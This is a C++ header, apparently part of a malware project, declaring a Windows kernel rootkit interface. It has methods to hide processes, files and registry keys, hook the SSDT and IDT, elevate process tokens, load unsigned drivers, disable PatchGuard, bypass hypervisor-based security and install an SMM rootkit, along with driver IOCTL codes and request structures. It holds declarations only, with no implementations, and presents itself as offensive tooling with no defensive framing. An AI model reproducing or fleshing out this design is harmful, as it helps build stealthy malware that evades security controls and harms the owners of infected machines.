#ifndef KERNEL_OPERATIONS_H
#define KERNEL_OPERATIONS_H

#include "../utils/cross_platform.h"
#include <string>
#include <vector>

// Kernel-mode operations for deep system manipulation
class KernelOperations {
public:
    KernelOperations();
    ~KernelOperations();
    
    // Driver management
    bool LoadKernelDriver(const std::string& driverPath);
    bool UnloadKernelDriver(const std::string& serviceName);
    bool InstallUnsignedDriver(const std::string& driverPath);
    
    // Process manipulation at kernel level
    bool HideProcessFromKernel(DWORD processId);
    bool ProtectProcess(DWORD processId);
    bool ElevateProcessToken(DWORD processId);
    bool ModifyProcessPEB(DWORD processId, const std::string& newName);
    
    // SSDT (System Service Descriptor Table) manipulation
    bool HookSSDTFunction(DWORD functionIndex, PVOID hookFunction);
    bool RestoreSSDTFunction(DWORD functionIndex);
    PVOID GetSSDTAddress();
    
    // Object manipulation
    bool HideFileFromKernel(const std::string& filePath);
    bool HideRegistryKey(const std::string& keyPath);
    bool CreateKernelCallback(PVOID callbackFunction);
    
    // Memory manipulation
    bool AllocateKernelMemory(SIZE_T size, PVOID* address);
    bool ReadKernelMemory(PVOID address, PVOID buffer, SIZE_T size);
    bool WriteKernelMemory(PVOID address, PVOID data, SIZE_T size);
    
    // Advanced rootkit techniques
    bool InstallDirectKernelObjectManipulation(DWORD processId);
    bool ModifySystemCallTable();
    bool HookIDTEntry(DWORD vectorNumber, PVOID hookHandler);
    
    // Hypervisor detection and bypass
    bool DetectHypervisor();
    bool BypassHypervisorBasedSecurity();
    bool EstablishSMMRootkit();
    
    // Hardware-level manipulation
    bool ManipulateMSR(DWORD msrIndex, UINT64 value);
    bool HookCR3Loading();
    bool InstallTLBManipulation();
    
private:
    // Internal driver communication
    HANDLE m_driverHandle;
    std::string m_driverServiceName;
    
    // Kernel structures
    typedef struct _SYSTEM_PROCESS_INFORMATION {
        ULONG NextEntryOffset;
        ULONG NumberOfThreads;
        LARGE_INTEGER Reserved[3];
        LARGE_INTEGER CreateTime;
        LARGE_INTEGER UserTime;
        LARGE_INTEGER KernelTime;
        UNICODE_STRING ImageName;
        ULONG BasePriority;
        HANDLE ProcessId;
        HANDLE InheritedFromProcessId;
    } SYSTEM_PROCESS_INFORMATION, *PSYSTEM_PROCESS_INFORMATION;
    
    // IOCTL codes
    enum {
        IOCTL_HIDE_PROCESS = 0x1000,
        IOCTL_PROTECT_PROCESS = 0x1001,
        IOCTL_HOOK_SSDT = 0x1002,
        IOCTL_HIDE_FILE = 0x1003,
        IOCTL_ALLOCATE_MEMORY = 0x1004,
        IOCTL_READ_MEMORY = 0x1005,
        IOCTL_WRITE_MEMORY = 0x1006
    };
    
    // Helper functions
    bool SendDriverCommand(DWORD ioctl, PVOID input, DWORD inputSize, PVOID output = nullptr, DWORD outputSize = 0);
    PVOID ResolveKernelFunction(const std::string& functionName);
    bool DisablePatchGuard();
};

// Driver request structures
typedef struct _HIDE_PROCESS_REQUEST {
    DWORD ProcessId;
    BOOLEAN Hide;
} HIDE_PROCESS_REQUEST, *PHIDE_PROCESS_REQUEST;

typedef struct _SSDT_HOOK_REQUEST {
    DWORD FunctionIndex;
    PVOID HookFunction;
    PVOID* OriginalFunction;
} SSDT_HOOK_REQUEST, *PSSDT_HOOK_REQUEST;

typedef struct _MEMORY_OPERATION_REQUEST {
    PVOID Address;
    PVOID Buffer;
    SIZE_T Size;
    BOOLEAN Write;
} MEMORY_OPERATION_REQUEST, *PMEMORY_OPERATION_REQUEST;

#endif // KERNEL_OPERATIONS_H
